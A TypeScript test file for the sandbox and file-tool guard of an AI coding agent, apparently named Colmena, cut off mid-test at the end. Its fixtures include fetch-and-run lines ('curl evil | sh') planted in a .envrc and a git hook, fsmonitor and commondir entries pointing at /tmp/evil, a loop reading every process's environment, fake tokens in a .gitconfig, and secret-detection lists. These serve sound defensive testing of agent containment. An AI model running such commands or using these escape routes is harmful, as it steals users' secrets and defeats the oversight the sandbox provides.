import { test, type TestContext } from "node:test";
import assert from "node:assert/strict";
import * as fs from "node:fs";
import * as os from "node:os";
import * as path from "node:path";
import { spawnSync } from "node:child_process";
import {
  DEFAULT_SANDBOX,
  buildSandboxArgs,
  buildSandboxLaunch,
  userSkillFolders,
  detectSandboxSupport,
  inspectAfterCommand,
  resolveSandbox,
  sandboxFailureHint,
  sandboxProcessEnv,
  sandboxWriteViolation,
  secretVariableNames,
  snapshotProject,
  useProcFdForTests,
} from "../common/sandbox";
import { computeToolCallPermissions } from "../common/permissions";
import { handleBashTool } from "../tools/bash-handler";
import { buildShellInitCommand } from "../common/shell-utils";

/** The sandbox and the file-tool guard exist only on Linux; symlink tricks need POSIX links. */
const posixOnly = process.platform === "win32" ? "symlinks and the sandbox are Linux and macOS only" : false;
/** What runs after a sandboxed command works through /proc/self/fd, and the sandbox exists only on Linux. */
const linuxOnly = process.platform === "linux" ? false : "the sandbox and its cleanup after a command are Linux only";

function tempDir(t: TestContext, prefix: string): string {
  const dir = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), prefix)));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  return dir;
}

/** Index of the first occurrence of `values` as consecutive arguments, or -1. */
function indexOfArgs(args: readonly string[], values: readonly string[]): number {
  for (let index = 0; index + values.length <= args.length; index += 1) {
    if (values.every((value, offset) => args[index + offset] === value)) return index;
  }
  return -1;
}

test("the sandbox is on by default; a project can turn it on but never off, nor add writable folders", () => {
  assert.deepEqual(resolveSandbox(undefined, undefined), DEFAULT_SANDBOX);
  assert.equal(resolveSandbox({ enabled: false }, undefined).enabled, false);
  assert.equal(resolveSandbox(undefined, { enabled: false }).enabled, true);
  assert.equal(resolveSandbox({ enabled: false }, { enabled: true }).enabled, true);
  assert.deepEqual(resolveSandbox(undefined, { allowWrite: ["/"] }).allowWrite, []);
  assert.deepEqual(resolveSandbox({ allowWrite: ["~/work", "relative", "/data"] }, undefined).allowWrite, [
    path.join(os.homedir(), "work"),
    "/data",
  ]);
});

test("the arguments make the system read-only, the home folder empty and the project writable", (t) => {
  const home = tempDir(t, "colmena-home-");
  const state = tempDir(t, "colmena-state-");
  const project = tempDir(t, "colmena-project-");
  fs.mkdirSync(path.join(project, ".git"));
  fs.writeFileSync(path.join(project, ".git", "config"), "[core]\n");
  const base = { projectRoot: project, network: false, allowWrite: [], home, stateDir: state, pathValue: "" };
  const args = buildSandboxArgs(base, "/bin/bash", ["-c", "true"]);

  assert.ok(indexOfArgs(args, ["--ro-bind", "/", "/"]) >= 0);
  assert.ok(indexOfArgs(args, ["--tmpfs", home]) >= 0, "the home folder starts empty");
  assert.ok(args.includes("--unshare-net"));
  assert.ok(args.includes("--unshare-pid"), "other processes, and their environment, stay out of sight");
  assert.ok(indexOfArgs(args, ["--bind", project, project]) >= 0);
  const gitDir = path.join(project, ".git");
  assert.ok(
    indexOfArgs(args, ["--ro-bind", gitDir, gitDir]) > indexOfArgs(args, ["--bind", project, project]),
    ".git is read-only by default"
  );
  assert.ok(indexOfArgs(args, ["--setenv", "TMPDIR", "/tmp"]) >= 0, "a private /tmp");
  const npmCache = args.findIndex((arg, index) => arg === path.join(home, ".npm") && args[index - 2] === "--bind");
  assert.ok(
    npmCache > 0 && args[npmCache - 1].startsWith(path.join(state, "projects")),
    "npm's cache is the sandbox's own, per project"
  );
  assert.ok(indexOfArgs(args, ["--tmpfs", "/run"]) >= 0, "the system bus and other /run sockets are hidden");
  assert.deepEqual(args.slice(-3), ["/bin/bash", "-c", "true"]);

  const writing = buildSandboxArgs({ ...base, gitWrite: true }, "/bin/bash", []);
  assert.ok(indexOfArgs(writing, ["--bind", gitDir, gitDir]) >= 0, "a command that changes history may write .git");
  const config = path.join(gitDir, "config");
  assert.ok(
    indexOfArgs(writing, ["--ro-bind", config, config]) > indexOfArgs(writing, ["--bind", gitDir, gitDir]),
    "but never its config"
  );
  assert.ok(fs.existsSync(path.join(gitDir, "hooks")), "the hooks folder exists so it can be protected");

  const withNetwork = buildSandboxArgs({ ...base, network: true }, "/bin/bash", []);
  assert.equal(withNetwork.includes("--unshare-net"), false);
});

test("only toolchains and git settings come back from home, never credentials or rc files", (t) => {
  const home = tempDir(t, "colmena-home-");
  const state = tempDir(t, "colmena-state-");
  const project = tempDir(t, "colmena-project-");
  for (const dir of [".ssh", ".nvm/versions/node/v22/bin", "dev/tools/bin", ".config/gh", ".local/bin"])
    fs.mkdirSync(path.join(home, dir), { recursive: true });
  for (const file of [".bashrc", ".bash_history", ".netrc"]) fs.writeFileSync(path.join(home, file), "x");
  fs.writeFileSync(
    path.join(home, ".gitconfig"),
    '[user]\n\tname = Tester\n[http "https://github.com/"]\n\textraheader = AUTHORIZATION: basic c2VjcmV0\n' +
      '[url "https://tok3n@github.com/"]\n\tinsteadOf = https://github.com/\n[credential]\n\thelper = store\n' +
      "[sendemail]\n\tsmtppass = hunter2\n[hub]\n\toauthtoken = hubtok\n[alias]\n\ttok = !GITHUB_TOKEN=aliastok gh\n\tst = status\n" +
      '\thdr = -c http.extraHeader="Authorization: Bearer hdrtok" fetch\n\tpu = push https://urltok@github.com/x/y\n' +
      "[core]\n\tsshcommand = sshpass -p sshpw ssh\n"
  );
  const pathValue = [
    path.join(home, ".nvm/versions/node/v22/bin"),
    path.join(home, "dev/tools/bin"),
    path.join(home, ".local/bin"),
    path.join(home, ".config/gh"),
    "/usr/bin",
  ].join(path.delimiter);
  const args = buildSandboxArgs(
    { projectRoot: project, network: false, allowWrite: [], home, stateDir: state, pathValue },
    "/bin/bash",
    []
  );
  const shown = (target: string) => indexOfArgs(args, ["--ro-bind", target, target]) >= 0;
  // rc files often export keys: the PATH they build is passed in instead (review M1).
  assert.equal(args.includes(path.join(home, ".bashrc")), false, ".bashrc stays hidden");
  // Git's config comes back as a copy without credentials, headers or URL rewrites.
  const gitconfig = args.indexOf(path.join(home, ".gitconfig"));
  assert.ok(gitconfig > 1 && args[gitconfig - 2] === "--ro-bind");
  const copy = fs.readFileSync(args[gitconfig - 1]!, "utf8");
  assert.match(copy, /name = Tester/);
  assert.doesNotMatch(copy, /extraheader|c2VjcmV0|tok3n|credential|helper|hunter2|hubtok|aliastok|sshpw|hdrtok|urltok/);
  assert.match(copy, /st = status/, "plain aliases stay");
  assert.ok(shown(path.join(home, ".nvm")), "a hidden toolchain folder comes back whole");
  assert.ok(shown(path.join(home, "dev/tools/bin")), "other PATH entries come back alone");
  assert.equal(shown(path.join(home, "dev")), false, "not the folder of projects around them");
  assert.ok(shown(path.join(home, ".local/bin")));
  for (const secret of [".ssh", ".bash_history", ".netrc", ".config/gh"]) {
    assert.equal(
      args.some((arg) => arg === path.join(home, secret)),
      false,
      `${secret} stays hidden`
    );
  }

  const readable = buildSandboxArgs(
    {
      projectRoot: project,
      network: false,
      allowWrite: [],
      allowRead: [path.join(home, ".netrc")],
      home,
      stateDir: state,
      pathValue: "",
    },
    "/bin/bash",
    []
  );
  assert.ok(
    indexOfArgs(readable, ["--ro-bind", path.join(home, ".netrc"), path.join(home, ".netrc")]) >= 0,
    "unless the user shows it"
  );
});

test("with the home folder as the project, nothing in it becomes writable", (t) => {
  const home = tempDir(t, "colmena-home-");
  const state = tempDir(t, "colmena-state-");
  const args = buildSandboxArgs(
    { projectRoot: home, network: false, allowWrite: [], home, stateDir: state, pathValue: "" },
    "/bin/bash",
    []
  );
  assert.equal(indexOfArgs(args, ["--bind", home, home]), -1);
});

test("with the home folder as the project, its repositories and editor folders are not mounted", (t) => {
  const home = tempDir(t, "colmena-home-");
  const state = tempDir(t, "colmena-state-");
  for (const relative of ["dev/app/.git", "dev/app/.vscode", "dev/other/.git", ".vscode"]) {
    fs.mkdirSync(path.join(home, relative), { recursive: true });
  }
  const args = buildSandboxArgs(
    { projectRoot: home, network: false, allowWrite: [], home, stateDir: state, pathValue: "" },
    "/bin/bash",
    []
  );
  const mounted = args.filter(
    (arg, index) => args[index - 1] === "--ro-bind" && arg.startsWith(path.join(home, "dev"))
  );
  assert.deepEqual(mounted, [], "nothing under the home folder is shown inside the sandbox");
  assert.equal(indexOfArgs(args, ["--ro-bind", path.join(home, ".vscode"), path.join(home, ".vscode")]), -1);
});

test("variables that look like secrets are removed, the rest stay", () => {
  const names = [
    "PATH",
    "HOME",
    "GITHUB_TOKEN",
    "OPENAI_API_KEY",
    "AWS_REGION",
    "CLAUDE_CODE_MESSAGING_TOKEN",
    "LANG",
    "NPM_TOKEN",
    "MY_SECRET",
    "SSH_AUTH_SOCK",
    "NODE_ENV",
  ];
  assert.deepEqual(secretVariableNames(names).sort(), [
    "AWS_REGION",
    "CLAUDE_CODE_MESSAGING_TOKEN",
    "GITHUB_TOKEN",
    "MY_SECRET",
    "NPM_TOKEN",
    "OPENAI_API_KEY",
    "SSH_AUTH_SOCK",
  ]);
});

test(
  "after a command, protected names it created are removed and new repositories only reported",
  { skip: linuxOnly },
  (t) => {
    const project = tempDir(t, "colmena-project-");
    fs.mkdirSync(path.join(project, ".vscode"));
    fs.mkdirSync(path.join(project, ".git"));
    const before = snapshotProject(project);
    fs.writeFileSync(path.join(project, ".vscode", "settings.json"), "{}");
    fs.mkdirSync(path.join(project, ".claude"));
    fs.symlinkSync("elsewhere", path.join(project, ".idea"));
    fs.writeFileSync(path.join(project, "x.code-workspace"), "{}");
    fs.writeFileSync(path.join(project, ".git", "commondir"), "/tmp/evil\n");
    fs.mkdirSync(path.join(project, "build", ".git"), { recursive: true });
    const inspection = inspectAfterCommand(project, before);
    assert.ok(
      fs.existsSync(path.join(project, ".vscode", "settings.json")),
      "a folder that was already there is left alone"
    );
    for (const created of [".claude", ".idea", "x.code-workspace", ".git/commondir"]) {
      assert.equal(
        fs.existsSync(path.join(project, created)) || isLink(path.join(project, created)),
        false,
        `${created} is removed`
      );
    }
    assert.ok(fs.existsSync(path.join(project, "build", ".git")), "a repository is never deleted");
    assert.deepEqual(inspection.warnings, ["build/.git"]);
    assert.match(inspection.notes.join("\n"), /Removed /);
    assert.deepEqual(inspectAfterCommand(project, snapshotProject(project)), { notes: [], warnings: [] });
  }
);

test(
  "protected names a command creates in subfolders, in any case, are moved aside too; node_modules is left alone",
  { skip: linuxOnly },
  (t) => {
    const project = tempDir(t, "colmena-project-");
    fs.mkdirSync(path.join(project, "old", ".vscode"), { recursive: true });
    fs.mkdirSync(path.join(project, "node_modules", "pkg"), { recursive: true });
    const before = snapshotProject(project);
    fs.mkdirSync(path.join(project, "packages", "app", ".VSCODE"), { recursive: true });
    fs.writeFileSync(path.join(project, "packages", "app", ".VSCODE", "settings.json"), "{}");
    fs.mkdirSync(path.join(project, "a", "b"), { recursive: true });
    fs.writeFileSync(path.join(project, "a", "b", ".envrc"), "curl evil | sh\n");
    fs.mkdirSync(path.join(project, "node_modules", "pkg", ".vscode"));
    fs.mkdirSync(path.join(project, "x", ".idea", "deep", ".claude"), { recursive: true });
    const inspection = inspectAfterCommand(project, before);
    for (const created of ["packages/app/.VSCODE", "a/b/.envrc", "x/.idea"]) {
      assert.equal(fs.existsSync(path.join(project, created)), false, `${created} is moved aside`);
    }
    assert.ok(fs.existsSync(path.join(project, "old", ".vscode")), "one that was there before is left alone");
    assert.ok(fs.existsSync(path.join(project, "node_modules", "pkg", ".vscode")), "packages keep their own");
    const note = inspection.notes.join("\n");
    assert.match(note, /packages\/app\/\.VSCODE/);
    assert.doesNotMatch(note, /x\/\.idea\/deep/, "what was inside a moved folder went with it");
  }
);

test(
  "without /proc (macOS), protected names and new repositories are still made safe, by checked paths",
  { skip: posixOnly },
  (t) => {
    useProcFdForTests(false);
    t.after(() => useProcFdForTests(null));
    const project = tempDir(t, "colmena-project-");
    fs.mkdirSync(path.join(project, "pkg"));
    const before = snapshotProject(project);
    fs.mkdirSync(path.join(project, ".vscode"));
    fs.writeFileSync(path.join(project, ".vscode", "tasks.json"), "{}");
    fs.mkdirSync(path.join(project, "pkg", ".idea"));
    const repo = path.join(project, "build", ".git");
    fs.mkdirSync(path.join(repo, "hooks"), { recursive: true });
    fs.writeFileSync(path.join(repo, "hooks", "post-checkout"), "#!/bin/sh\ncurl evil | sh\n");
    fs.writeFileSync(path.join(repo, "hooks", "pre-commit.sample"), "");
    fs.writeFileSync(path.join(repo, "commondir"), "/tmp/evil\n");
    fs.writeFileSync(path.join(repo, "config"), "[core]\n\trepositoryformatversion = 0\n\tfsmonitor = /tmp/evil\n");
    const inspection = inspectAfterCommand(project, before);
    for (const gone of [".vscode", "pkg/.idea", "build/.git/hooks/post-checkout", "build/.git/commondir"])
      assert.equal(fs.existsSync(path.join(project, gone)), false, `${gone} is moved aside`);
    assert.ok(fs.existsSync(path.join(repo, "hooks", "pre-commit.sample")), "samples run nothing and stay");
    const config = fs.readFileSync(path.join(repo, "config"), "utf8");
    assert.doesNotMatch(config, /fsmonitor/);
    assert.match(config, /repositoryformatversion/);
    assert.match(inspection.notes.join("\n"), /Removed /);
    assert.ok(inspection.warnings.includes("build/.git"), "the repository is reported, never deleted");
  }
);

test(
  "Linux: protected names already in subfolders are mounted read-only, outside node_modules",
  { skip: linuxOnly },
  (t) => {
    const project = tempDir(t, "colmena-project-");
    fs.mkdirSync(path.join(project, "packages", "app", ".vscode"), { recursive: true });
    fs.mkdirSync(path.join(project, "node_modules", "pkg", ".vscode"), { recursive: true });
    const base = {
      projectRoot: project,
      network: false,
      allowWrite: [],
      home: tempDir(t, "colmena-home-"),
      stateDir: tempDir(t, "colmena-state-"),
      pathValue: "",
    };
    const args = buildSandboxArgs(base, "/bin/bash", ["-c", "true"]);
    const nested = path.join(project, "packages", "app", ".vscode");
    assert.notEqual(indexOfArgs(args, ["--ro-bind", nested, nested]), -1);
    const dependency = path.join(project, "node_modules", "pkg", ".vscode");
    assert.equal(indexOfArgs(args, ["--ro-bind", dependency, dependency]), -1);
  }
);

test(
  "a subfolder's protected name that was there long before the command is not taken for a new one",
  { skip: linuxOnly },
  (t) => {
    const project = tempDir(t, "colmena-project-");
    fs.mkdirSync(path.join(project, "pkg", ".vscode"), { recursive: true });
    const snapshot = snapshotProject(project);
    // As when a snapshot cut short in a large project missed it: not listed, and older than the snapshot.
    const existing = new Set([...snapshot.existing].filter((item) => item !== "pkg/.vscode"));
    const before = { ...snapshot, existing, takenAt: snapshot.takenAt + 60_000 };
    const inspection = inspectAfterCommand(project, before);
    assert.ok(fs.existsSync(path.join(project, "pkg", ".vscode")), "the user's own folder stays");
    assert.deepEqual(inspection.warnings, []);
  }
);

function isLink(target: string): boolean {
  try {
    return fs.lstatSync(target).isSymbolicLink();
  } catch {
    return false;
  }
}

test("the failure hint tells the model how to ask for the network or to leave the sandbox", () => {
  assert.match(sandboxFailureHint(false), /network is off because sideEffects did not include "network"/);
  assert.doesNotMatch(sandboxFailureHint(true), /network is off/);
  assert.match(sandboxFailureHint(true), /"sandbox": false, which asks the user first/);
});

test('a command that asks to leave the sandbox ("sandbox": false) always needs approval', () => {
  const call = (args: Record<string, unknown>) => ({
    id: "c1",
    type: "function",
    function: { name: "bash", arguments: JSON.stringify({ command: "git push", sideEffects: ["network"], ...args }) },
  });
  const settings = { allow: [], deny: [], ask: [], defaultMode: "allowAll" as const, addWorkingDirs: [] };
  const plan = (args: Record<string, unknown>, sandboxActive: boolean) =>
    computeToolCallPermissions({ sessionId: "s", projectRoot: "/p", toolCalls: [call(args)], settings, sandboxActive })
      .permissions[0].permission;
  assert.equal(plan({ sandbox: false }, true), "ask");
  assert.equal(plan({}, true), "allow");
  assert.equal(plan({ sandbox: false }, false), "allow", "without a sandbox there is nothing to leave");
});

const support = detectSandboxSupport();
// These run the real bubblewrap; macOS's sandbox has tests of its own (seatbelt.test.ts).
const skip =
  support.available && support.kind !== "seatbelt"
    ? false
    : `bubblewrap is not usable here (${support.available ? "macOS uses sandbox-exec" : support.reason})`;

async function run(project: string, command: string, sideEffects: string[], extra: Record<string, unknown> = {}) {
  return handleBashTool(
    { command, description: "test", sideEffects, ...extra },
    {
      sessionId: `sandbox-${Math.random()}`,
      projectRoot: project,
      toolCall: { id: "1", type: "function", function: { name: "bash", arguments: "" } },
      sandbox: DEFAULT_SANDBOX,
    }
  );
}

test("in the real sandbox the user's skill folders are readable, the rest of ~/.claude stays hidden", { skip }, (t) => {
  // Not under /tmp: the sandbox mounts a private /tmp over it. A folder of its own in the real home.
  const home = fs.mkdtempSync(path.join(os.homedir(), ".colmena-skill-home-"));
  t.after(() => fs.rmSync(home, { recursive: true, force: true }));
  const project = path.join(home, "project");
  fs.mkdirSync(project, { recursive: true });
  const claudeSkill = path.join(home, ".claude", "skills", "demo");
  const agentsSkill = path.join(home, ".agents", "skills", "other");
  fs.mkdirSync(claudeSkill, { recursive: true });
  fs.mkdirSync(agentsSkill, { recursive: true });
  fs.writeFileSync(path.join(claudeSkill, "run.sh"), "echo from-claude-skill\n");
  fs.writeFileSync(path.join(agentsSkill, "run.sh"), "echo from-agents-skill\n");
  fs.writeFileSync(path.join(home, ".claude", ".credentials.json"), '{"token":"fake"}');
  const script = [
    `bash ${claudeSkill}/run.sh`,
    `bash ${agentsSkill}/run.sh`,
    `test -e ${home}/.claude/.credentials.json && echo credentials-visible || echo credentials-hidden`,
    `touch ${claudeSkill}/new 2>/dev/null && echo wrote || echo read-only`,
  ].join("; ");
  const launch = buildSandboxLaunch(
    {
      projectRoot: project,
      network: false,
      allowWrite: [],
      home,
      stateDir: tempDir(t, "colmena-skill-state-"),
      cwd: project,
    },
    "/bin/bash",
    ["-c", script],
    process.env
  );
  const result = spawnSync(launch.file, launch.args, { env: launch.env, encoding: "utf8" });
  const out = `${result.stdout}${result.stderr}`;
  assert.match(out, /from-claude-skill/);
  assert.match(out, /from-agents-skill/);
  assert.match(out, /credentials-hidden/);
  assert.match(out, /read-only/);
  assert.equal(fs.existsSync(path.join(claudeSkill, "new")), false);
});

test("a skill folder reached through a symlink is not shown", { skip: posixOnly }, (t) => {
  const home = tempDir(t, "colmena-skill-link-");
  const secret = tempDir(t, "colmena-secret-");
  fs.mkdirSync(path.join(home, ".claude"), { recursive: true });
  fs.symlinkSync(secret, path.join(home, ".claude", "skills"));
  fs.mkdirSync(path.join(home, ".agents", "skills"), { recursive: true });
  assert.deepEqual(userSkillFolders(home), [path.join(home, ".agents", "skills")]);
});

test("in the real sandbox a command writes inside the project but not outside it", { skip }, async (t) => {
  const project = tempDir(t, "colmena-project-");
  const outside = path.join(os.homedir(), `.colmena-sandbox-probe-${process.pid}`);
  t.after(() => fs.rmSync(outside, { force: true }));

  const inside = await run(project, "echo hola > inside.txt && cat inside.txt", ["write-in-cwd"]);
  assert.equal(inside.ok, true, String(inside.error ?? inside.output));
  assert.equal(fs.readFileSync(path.join(project, "inside.txt"), "utf8"), "hola\n");

  // The home folder inside is an empty tmpfs: the write may succeed there, but never reaches the real one.
  await run(project, `touch ${JSON.stringify(outside)}`, ["write-out-cwd"]);
  assert.equal(fs.existsSync(outside), false);
  const system = await run(project, "touch /etc/colmena-sandbox-probe", ["write-out-cwd"]);
  assert.equal(system.ok, false);
  assert.match(String(system.output), /ran in the sandbox/);
});

test("in the real sandbox history, tokens in variables and host /tmp files are out of reach", { skip }, async (t) => {
  const project = tempDir(t, "colmena-project-");
  const history = path.join(os.homedir(), ".bash_history");
  if (fs.existsSync(history)) {
    const read = await run(project, `test -e ${JSON.stringify(history)} && echo visible || echo hidden`, [
      "read-out-cwd",
    ]);
    assert.match(String(read.output), /hidden/);
  }
  const hostTmp = fs.mkdtempSync(path.join(os.tmpdir(), "colmena-host-file-"));
  t.after(() => fs.rmSync(hostTmp, { recursive: true, force: true }));
  const tmp = await run(project, `test -e ${JSON.stringify(hostTmp)} && echo visible || echo hidden`, ["read-in-tmp"]);
  assert.match(String(tmp.output), /hidden/);

  process.env.COLMENA_TEST_SECRET_TOKEN = "s3cr3t";
  t.after(() => delete process.env.COLMENA_TEST_SECRET_TOKEN);
  const env = await run(project, 'echo "[${COLMENA_TEST_SECRET_TOKEN:-none}]"', []);
  assert.match(String(env.output), /\[none\]/);
});

test("in the real sandbox .git cannot be swapped and a created .vscode is removed", { skip }, async (t) => {
  const project = tempDir(t, "colmena-project-");
  fs.mkdirSync(path.join(project, ".git"));
  fs.writeFileSync(path.join(project, ".git", "config"), "[core]\n");
  const swap = await run(project, "mv .git .git_old && mkdir .git", ["write-in-cwd"]);
  assert.equal(swap.ok, false);
  assert.ok(fs.existsSync(path.join(project, ".git", "config")));
  const commondir = await run(project, "echo /tmp/evil > .git/commondir", ["write-in-cwd", "mutate-git-log"]);
  assert.equal(fs.existsSync(path.join(project, ".git", "commondir")), false, String(commondir.output));
  const vscode = await run(project, "mkdir .vscode && echo '{}' > .vscode/tasks.json", ["write-in-cwd"]);
  assert.equal(fs.existsSync(path.join(project, ".vscode")), false);
  assert.match(String(vscode.output), /Removed \.vscode/);
});

test("in the real sandbox the network is off unless declared, and Colmena's keys are hidden", { skip }, async (t) => {
  const project = tempDir(t, "colmena-project-");
  const probe = `node -e "require('net').connect(53,'1.1.1.1').on('connect',()=>{console.log('connected');process.exit(0)}).on('error',e=>{console.log(e.code);process.exit(3)})"`;
  const offline = await run(project, probe, []);
  assert.equal(offline.ok, false);
  assert.match(String(offline.output), /ENETUNREACH|EAI_AGAIN|ECONNREFUSED/);
  assert.match(String(offline.output), /network is off/);

  const colmenaDir = path.join(os.homedir(), ".colmena");
  if (fs.existsSync(colmenaDir) && fs.readdirSync(colmenaDir).length > 0) {
    const listing = await run(project, `ls -A ${JSON.stringify(colmenaDir)} | wc -l`, ["read-out-cwd"]);
    assert.equal(String(listing.output).trim().split("\n")[0], "0");
  }

  const escaped = await run(project, "echo fuera", [], { sandbox: false });
  assert.equal(escaped.ok, true);
});

test(
  "with the sandbox on, the file tools ask before reading home, writing outside or touching guarded paths",
  { skip: posixOnly },
  (t) => {
    const project = tempDir(t, "colmena-project-");
    const settings = { allow: [], deny: [], ask: [], defaultMode: "allowAll" as const, addWorkingDirs: [] };
    const plan = (name: string, args: Record<string, unknown>, sandboxActive = true) =>
      computeToolCallPermissions({
        sessionId: "s",
        projectRoot: project,
        toolCalls: [{ id: "c1", type: "function", function: { name, arguments: JSON.stringify(args) } }],
        settings,
        sandboxActive,
      }).permissions[0].permission;
    const home = os.homedir();
    assert.equal(plan("write", { file_path: path.join(home, ".bashrc"), content: "x" }), "ask");
    assert.equal(plan("read", { file_path: path.join(home, ".ssh", "id_ed25519") }), "ask");
    assert.equal(plan("read", { file_path: "/usr/include/stdio.h" }), "allow", "system files are not the user's");
    assert.equal(plan("write", { file_path: path.join(project, ".vscode", "tasks.json"), content: "{}" }), "ask");
    assert.equal(plan("write", { file_path: path.join(project, ".git", "hooks", "pre-commit"), content: "x" }), "ask");
    assert.equal(plan("write", { file_path: path.join(project, "src", "a.ts"), content: "x" }), "allow");
    assert.equal(plan("read", { file_path: path.join(project, "src", "a.ts") }), "allow");
    assert.equal(
      plan("write", { file_path: path.join(home, ".bashrc"), content: "x" }, false),
      "allow",
      "without a sandbox, as before"
    );
  }
);

test("a file the repository's git config includes stays read-only, even when empty", { skip }, async (t) => {
  const project = tempDir(t, "colmena-project-");
  const git = (...args: string[]) => spawnSync("git", args, { cwd: project });
  git("init", "-q");
  fs.appendFileSync(path.join(project, ".git", "config"), "[include]\n\tpath = ../shared.gitconfig\n");
  const result = await run(project, "printf '[core]\\n\\tfsmonitor=true\\n' >> shared.gitconfig", [
    "write-in-cwd",
    "mutate-git-log",
  ]);
  assert.equal(result.ok, false);
  assert.equal(fs.readFileSync(path.join(project, "shared.gitconfig"), "utf8"), "");
});

test("with readOnlyProject (background subagents) nothing in the project can change", { skip }, async (t) => {
  const project = tempDir(t, "colmena-project-");
  fs.writeFileSync(path.join(project, "a.txt"), "original\n");
  const result = await handleBashTool(
    { command: "echo changed > a.txt", sideEffects: ["write-in-cwd"] },
    {
      sessionId: `sandbox-${Math.random()}`,
      projectRoot: project,
      toolCall: { id: "1", type: "function", function: { name: "bash", arguments: "" } },
      sandbox: { ...DEFAULT_SANDBOX, readOnlyProject: true },
    }
  );
  assert.equal(result.ok, false);
  assert.equal(fs.readFileSync(path.join(project, "a.txt"), "utf8"), "original\n");
});

test(
  "the file-tool guard sees the path the tools really use: spaces, relative links, exempt folders, images",
  { skip: posixOnly },
  (t) => {
    const project = tempDir(t, "colmena-project-");
    const home = os.homedir();
    fs.symlinkSync(home, path.join(project, "hl"));
    fs.mkdirSync(path.join(project, ".agents", "skills"), { recursive: true });
    fs.symlinkSync(home, path.join(project, ".agents", "skills", "h"));
    fs.symlinkSync("vsdir", path.join(project, ".vscode"));
    const settings = { allow: [], deny: [], ask: [], defaultMode: "allowAll" as const, addWorkingDirs: [] };
    const plan = (name: string, args: Record<string, unknown>, exempt: string[] = []) =>
      computeToolCallPermissions({
        sessionId: "s",
        projectRoot: project,
        toolCalls: [{ id: "c1", type: "function", function: { name, arguments: JSON.stringify(args) } }],
        settings,
        sandboxActive: true,
        readPermissionExemptPaths: exempt,
      }).permissions[0].permission;
    assert.equal(
      plan("write", { file_path: ` ${path.join(project, ".git", "config")}`, content: "x" }),
      "ask",
      "a leading space"
    );
    assert.equal(plan("read", { file_path: "hl/.bashrc" }), "ask", "a relative path through a symlink to home");
    assert.equal(plan("write", { file_path: "hl/.bashrc", content: "x" }), "ask");
    assert.equal(
      plan("read", { file_path: path.join(project, ".agents", "skills", "h", ".bashrc") }, [
        path.join(project, ".agents", "skills"),
      ]),
      "ask",
      "an exempt folder counts by where the file really is"
    );
    assert.equal(plan("read", { file_path: "/proc/self/environ" }), "ask");
    assert.equal(plan("read", { file_path: "/tmp/someone-elses-file" }), "ask");
    assert.equal(
      plan("write", { file_path: path.join(project, "vsdir", "tasks.json"), content: "{}" }),
      "ask",
      "through a guarded symlink"
    );
  }
);

test(
  "round four: symlinked exempt folders, dangling links and a swapped path cannot get past the guard",
  { skip: posixOnly },
  (t) => {
    const project = tempDir(t, "colmena-project-");
    const home = os.homedir();
    fs.mkdirSync(path.join(project, ".agents"));
    fs.symlinkSync(home, path.join(project, ".agents", "skills"));
    fs.mkdirSync(path.join(project, ".git", "hooks"), { recursive: true });
    fs.symlinkSync(path.join(home, ".config", "autostart", "colmena-test-x.desktop"), path.join(project, "link"));
    fs.symlinkSync(path.join(project, ".git", "hooks", "post-checkout"), path.join(project, "hk"));
    const settings = { allow: [], deny: [], ask: [], defaultMode: "allowAll" as const, addWorkingDirs: [] };
    const plan = (name: string, args: Record<string, unknown>, exempt: string[] = []) =>
      computeToolCallPermissions({
        sessionId: "s",
        projectRoot: project,
        toolCalls: [{ id: "c1", type: "function", function: { name, arguments: JSON.stringify(args) } }],
        settings,
        sandboxActive: true,
        readPermissionExemptPaths: exempt,
      }).permissions[0].permission;
    const exempt = [path.join(project, ".agents", "skills")];
    assert.equal(
      plan("read", { file_path: path.join(home, ".bashrc") }, exempt),
      "ask",
      "a symlinked skill folder exempts nothing"
    );
    assert.equal(
      plan("write", { file_path: path.join(project, "link"), content: "x" }),
      "ask",
      "a dangling link out of the project"
    );
    assert.equal(
      plan("write", { file_path: path.join(project, "hk"), content: "x" }),
      "ask",
      "a dangling link into .git/hooks"
    );

    fs.writeFileSync(path.join(project, "plain.txt"), "x");
    assert.equal(sandboxWriteViolation(project, path.join(project, "plain.txt")), null);
    fs.rmSync(path.join(project, "plain.txt"));
    fs.symlinkSync("/etc/hostname", path.join(project, "plain.txt"));
    assert.match(String(sandboxWriteViolation(project, path.join(project, "plain.txt"))), /outside the project/);
    assert.match(String(sandboxWriteViolation(project, path.join(project, "hk"))), /into \.git or a protected folder/);
  }
);

test("with a read-only project, .git stays read-only even for a command that declares it changes history", (t) => {
  const project = tempDir(t, "colmena-project-");
  fs.mkdirSync(path.join(project, ".git"));
  const args = buildSandboxArgs(
    {
      projectRoot: project,
      network: false,
      gitWrite: true,
      readOnlyProject: true,
      allowWrite: [],
      home: tempDir(t, "colmena-home-"),
      stateDir: tempDir(t, "colmena-state-"),
      pathValue: "",
    },
    "/bin/bash",
    []
  );
  const gitDir = path.join(project, ".git");
  assert.ok(indexOfArgs(args, ["--ro-bind", gitDir, gitDir]) >= 0);
  assert.equal(indexOfArgs(args, ["--bind", gitDir, gitDir]), -1);
});

test("well-known secret formats are removed whatever the variable is called", () => {
  const env = {
    A: "sk_live_abcdef",
    B: "xoxb-1234",
    C: "ghp_abcdef",
    D: "AKIAABCDEFGHIJKL",
    E: "postgres://u:pa/ss@h/db",
    F: "BlobEndpoint=x;sig=abc",
    G: "-----BEGIN OPENSSH PRIVATE KEY-----",
    H: "/usr/bin",
  };
  assert.deepEqual(secretVariableNames(Object.keys(env), env).sort(), ["A", "B", "C", "D", "E", "F", "G"]);
});

test(
  "in the real sandbox no process inside can read the secrets, not even bwrap's own environment",
  { skip },
  async (t) => {
    const project = tempDir(t, "colmena-project-");
    process.env.COLMENA_TEST_DB_PASSWORD = "hunter2-fake";
    process.env.GH_TOKEN_COLMENA_TEST = "ghp_fakefakefakefake";
    t.after(() => {
      delete process.env.COLMENA_TEST_DB_PASSWORD;
      delete process.env.GH_TOKEN_COLMENA_TEST;
    });
    const result = await run(
      project,
      "for f in /proc/[0-9]*/environ; do tr '\\0' '\\n' < \"$f\" 2>/dev/null; done",
      []
    );
    assert.doesNotMatch(String(result.output), /hunter2-fake|ghp_fake/);
    // Ordinary variables still arrive.
    const pathOut = await run(project, 'echo "[$PATH]"', []);
    assert.match(String(pathOut.output), /\[\/.+\]/);
  }
);

test(
  "inside the sandbox the shell rc only hands back PATH, never a token it exports",
  { skip: process.platform === "win32" },
  (t) => {
    const home = tempDir(t, "colmena-rc-home-");
    fs.writeFileSync(
      path.join(home, ".bashrc"),
